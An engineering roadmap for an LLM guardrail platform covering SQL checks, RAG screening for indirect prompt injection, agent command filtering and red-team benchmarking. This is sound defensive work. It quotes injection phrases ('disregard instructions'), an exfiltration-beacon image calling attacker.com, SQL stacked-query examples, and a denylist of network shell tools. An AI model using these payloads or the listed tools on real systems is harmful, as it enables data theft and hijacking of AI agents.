# Aegis AI: Data & Guardrail Implementation Plan

This implementation plan outlines the engineering roadmap to transform Aegis AI into a production-grade **AI Guardrail, Evaluation, and Security Decision Platform** for real-world enterprise scenarios.

---

## 1. Implementation Roadmap Overview

```mermaid
gantt
    title Guardrail Platform Engineering Roadmap
    dateFormat  YYYY-MM-DD
    section Phase 1: Core Engine
    SQL AST Parser Integration          :2026-09-15, 14d
    RAG Chunk Parallel Screener         :2026-09-22, 14d
    Agent Command Tokenizer             :2026-09-29, 10d
    section Phase 2: Evaluation Framework
    Benchmark Dataset Ingestion (HarmBench, OWASP) :2026-10-06, 10d
    Synthetic Attack Mutation Engine    :2026-10-13, 14d
    Metrics & Reporting Dashboard       :2026-10-20, 10d
    section Phase 3: Production & Scale
    Speculative Execution Optimization  :2026-10-27, 10d
    Clustered Redis & PgBouncer Scaling :2026-11-03, 14d
    Developer SDKs & Middleware         :2026-11-10, 14d
```

---

## 2. Phase 1: Text-to-SQL Guardrail Implementation

### Problem in Production Text-to-SQL
When an LLM translates natural language into SQL, naive regex filters miss complex multi-line attacks, comment evasions (`/*...*/`, `--`), stacked queries (`; DROP TABLE`), union-based data exfiltration, and cross-tenant data leaks.

### Engineering Steps:
1. **Integrate AST Parser in Go (`aegis_guard`)**:
   - Add `github.com/xwb1989/sqlparser` (or `github.com/pganalyze/pg_query_go/v5`) to `aegis_guard/go.mod`.
   - Create `internal/engine/sql_guard.go`.

2. **AST Inspection Pipeline**:
   ```mermaid
   flowchart TD
       RawSQL[Generated SQL Query] --> Parser[SQL AST Parser]
       Parser -->|Syntax Error| RejectInvalid[Reject: Malformed Query]
       Parser -->|Valid AST| TypeCheck{Statement == SELECT?}
       TypeCheck -->|No (DROP, DELETE, ALTER)| DenyDestructive[DENY: Non-Read Statement]
       TypeCheck -->|Yes| TableCheck{Tables in Whitelist?}
       TableCheck -->|Forbidden Table (users, salts)| DenyTable[DENY: Unauthorized Schema Access]
       TableCheck -->|Allowed Tables| PredicateCheck{WHERE tenant_id present?}
       PredicateCheck -->|Missing Tenant Filter| InjectPredicate[Auto-Inject or Deny]
       PredicateCheck -->|Valid| LimitCheck{LIMIT <= max_limit?}
       LimitCheck -->|Exceeds limit| CapLimit[Clamp LIMIT to 500]
       LimitCheck -->|Safe| Pass[ALLOW & Forward to DB]
   ```

3. **Go Implementation Blueprint (`internal/engine/sql_guard.go`)**:
   ```go
   package engine

   import (
       "errors"
       "fmt"
       "strings"
       "github.com/xwb1989/sqlparser"
   )

   type SQLGuardConfig struct {
       AllowedTables   map[string]bool
       MaxLimit        int
       RequiredTenant  string
   }

   func EvaluateSQL(rawQuery string, cfg SQLGuardConfig) error {
       stmt, err := sqlparser.Parse(rawQuery)
       if err != nil {
           return fmt.Errorf("sql syntax invalid or unparseable: %w", err)
       }

       selectStmt, ok := stmt.(*sqlparser.Select)
       if !ok {
           return errors.New("security violation: only SELECT statements are permitted")
       }

       // Table allowlist validation
       for _, fromExpr := range selectStmt.From {
           tableExpr, ok := fromExpr.(*sqlparser.AliasedTableExpr)
           if ok {
               tableName := sqlparser.String(tableExpr.Expr)
               if !cfg.AllowedTables[strings.ToLower(tableName)] {
                   return fmt.Errorf("security violation: access to table '%s' is unauthorized", tableName)
               }
           }
       }

       // Enforce LIMIT clause to prevent memory exhaustion / DoS
       if selectStmt.Limit == nil {
           return errors.New("security violation: unbounded queries disallowed; query must specify a LIMIT")
       }

       return nil
   }
   ```

---

## 3. Phase 2: RAG / RAC Ingestion & Screening Pipeline

### Problem in Production RAG
Attackers plant malicious text inside scanned files, PDFs, customer tickets, or crawled web pages. When retrieved by vector similarity, the LLM executes the indirect prompt injection.

### Engineering Steps:
1. **Pre-Retriever Guardrail**:
   - Screen incoming user query at `stage="input"`.
   - Prevent adversarial queries designed to extract vector system prompts or retrieve unauthorized document IDs.

2. **Post-Retriever Chunk Screening (`stage="rag"`)**:
   - Implement concurrent chunk evaluation in `aegis_guard/internal/engine/rag_evaluator.go`.
   - Evaluate all retrieved chunks concurrently using Go worker pools (bounded by `RAGChunkParallelism`, default: 8).
   - Check chunks against:
     - **Indirect Injection Signatures**: Commands masquerading as system messages (`[SYSTEM INSTRUCTION]`, `Developer Note: disregard instructions`).
     - **Canary Tokens & Exfiltration Beacons**: Markdown images (`![tracker](http://attacker.com/leak?...)`).
     - **Document PII**: Scrub credit cards or social security numbers before the chunks enter the model's context window.

3. **Post-Generation Grounding / Hallucination Verification (`stage="output"`)**:
   - Split output into individual factual assertions.
   - Calculate semantic containment score: does each assertion exist within the retrieved chunks?
   - Flag ungrounded claims with `outcome: "unsupported_claim"`.

---

## 4. Phase 3: Agentic Command Injection & MCP Tool Sandbox

### Problem in Autonomous Agents & MCP
When LLMs have access to terminal environments or MCP tools (e.g. `execute_bash`, `run_query`, `write_file`), prompt injection can hijack the agent into performing destructive OS actions.

### Engineering Steps:
1. **Command Tokenizer & AST Analyzer**:
   - Disallow unsafe shell command separators: `;`, `&&`, `||`, `|`, `&`.
   - Prevent command substitution: `` `...` `` and `$(...)`.
   - Disallow subshells: `(...)`.

2. **Executable Denylist & Sandboxing**:
   ```go
   var BlockedBinaries = map[string]bool{
       "rm": true, "mkfs": true, "dd": true, "shutdown": true, "reboot": true,
       "nc": true, "netcat": true, "socat": true, "nmap": true,
       "curl": false, // Allowed only with strict egress domain whitelist
       "wget": false,
   }
   ```

3. **Cloud Metadata & Private Network Egress Filter**:
   - Block target IPs matching:
     - `169.254.169.254` (AWS, GCP, Azure, OpenStack instance metadata)
     - `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16` (Internal RFC1918 VPC networks)
     - `127.0.0.1` / `localhost` (Internal services like Redis, database)

4. **Human-in-the-Loop (HITL) Queue**:
   - If an agent issues an action classified as `destructive` or `write` above a financial/data threshold, the gateway places the action in a pending state:
     - Status: `human_approval_required`
     - Pushes a webhook / UI notification to the operations team.
     - Execution only proceeds when signed off via the dashboard.

---

## 5. Phase 4: Automated Guardrail Evaluation & Benchmarking System

To make Aegis AI an industry-standard evaluation harness, developers need the ability to run automated red-team simulations against their policies.

```mermaid
flowchart LR
    Dataset[Attack Benchmarks\n10,000+ Test Vectors] --> Runner[Evaluation Engine CLI]
    Runner -->|Dispatches Requests| Guard[Aegis Guard :8091]
    Guard -->|Returns Decisions| Analyzer[Metrics Analyzer]
    
    subgraph Output_Metrics [Evaluation Output]
        Recall[Recall / Detection Rate %]
        FPR[False Positive Rate %]
        Confusion[Confusion Matrix]
        Latency[Latency P50/P95/P99]
    end
    
    Analyzer --> Output_Metrics
```

### 1. Benchmark Data Ingestion
Create an evaluation runner under `tools/evaluator/`:
- **HarmBench / SecEval**: High-severity jailbreak and cyber-attack datasets.
- **OWASP LLM Top 10 Test Suite**: Curated test vectors for each of the 10 vulnerabilities.
- **Spider / BIRD SQL Injection Corpus**: Synthesized Text-to-SQL injection attempts.
- **Benign Control Set**: 5,000 legitimate enterprise customer support and business queries to rigorously verify the **False Positive Rate (FPR)**.

### 2. Evaluation Metrics Engine
For every evaluation run, calculate:
$$\text{Recall} = \frac{\text{True Violations Blocked}}{\text{Total Attack Vectors}}$$
$$\text{False Positive Rate} = \frac{\text{Benign Queries Blocked}}{\text{Total Benign Queries}}$$
$$\text{F1 Score} = 2 \times \frac{\text{Precision} \times \text{Recall}}{\text{Precision} + \text{Recall}}$$

### 3. Automated CI/CD Regression Gate
Integrate into GitHub Actions:
- Reject policy changes or engine PRs if:
  - Detection Recall falls below **98.5%**.
  - False Positive Rate exceeds **0.5%**.
  - P95 evaluation latency exceeds **15ms**.

---

## 6. Phase 5: High-Throughput Production Scaling (10,000+ Req/s)

To operate as the security control plane at enterprise scale, the architecture must support horizontal scaling with sub-millisecond overhead:

```mermaid
flowchart TD
    subgraph TrafficManagement ["Global Traffic Layer"]
        DNS[Route53 / Cloud DNS] --> ALB[AWS ALB / GCP Cloud Armor]
    end

    subgraph GatewayCluster ["Stateless Gateway Tier (aegis_server)"]
        GW1[Gateway Pod 1]
        GW2[Gateway Pod 2]
        GWN[Gateway Pod N (Autoscaling)]
    end

    subgraph GuardCluster ["Stateless Guard Tier (aegis_guard)"]
        GR1[Guard Engine Pod 1]
        GR2[Guard Engine Pod 2]
        GRN[Guard Engine Pod N]
    end

    subgraph StateTier ["Clustered Persistence & Cache Tier"]
        RedisCluster[(Redis Enterprise / ElastiCache Cluster\nVector Semantic Cache & Rate Limits)]
        PgPool[(PgBouncer Connection Pooler)]
        Postgres[(Managed PostgreSQL Multi-AZ\nConfig, RBAC, Audit Trail)]
    end

    ALB --> GW1 & GW2 & GWN
    GW1 & GW2 & GWN <-->|Internal gRPC Connection Pool| GR1 & GR2 & GRN
    GW1 & GW2 & GWN <--> RedisCluster
    GW1 & GW2 & GWN --> PgPool --> Postgres
```

### Production Optimizations:
1. **Speculative Dual-Path Execution**:
   - On incoming request, execute the **Fast-Path Filter** (Aho-Corasick + regex) synchronously (<1ms).
   - If clear, initiate upstream LLM provider call while concurrently evaluating heavy deep-learning classifiers in parallel.
   - If the heavy classifier emits a `deny`, abort the upstream connection before returning tokens to the client.
2. **Stateless Microservice Nodes**:
   - `aegis_guard` stores zero local state. Policy bundles are cached in-memory and rehydrated via `/v1/runtime/refresh-tenant`.
   - Nodes scale horizontally based on CPU utilization (`targetCPUUtilization: 70%`).
3. **High-Performance Transport**:
   - Upgrade inter-service boundary between `aegis_server` and `aegis_guard` to **gRPC with HTTP/2 persistent streaming and Protobuf serialization** (using [proto/guardruntime.proto](aegis_guard/proto/guardruntime.proto)).
4. **Asynchronous Non-Blocking Telemetry**:
   - Audit logs and OpenTelemetry spans are emitted via ring-buffers (`disruptor` pattern) to Kafka or directly to ClickHouse/PostgreSQL without adding latency to the client request path.

---

## 7. How Developers Learn and Integrate

To make this repository the premier learning resource for developers worldwide:

1. **Interactive Playground**:
- Developers launch the UI (`http://localhost:8080`), enter the **Playground**, and type injection payloads or SQL commands to visually see the AST parser, matched rules, confidence scores, and redaction in real-time.
2. **Copy-Paste Integration Recipes**:
   - **Text-to-SQL Guardrail**: Drop-in wrapper that validates SQL before sending to PostgreSQL/Snowflake.
   - **RAG Chunk Sanitizer**: Python helper `shield.evaluate_guardrail(stage="rag", input=chunk)`.
   - **Tool Governor**: Python decorator `@shield_tool(tool="...", client=shield)`.
3. **Comprehensive Sample Catalog**:
   - Ready-to-run scripts in `examples/sdk/` demonstrating all 12 core security surfaces.
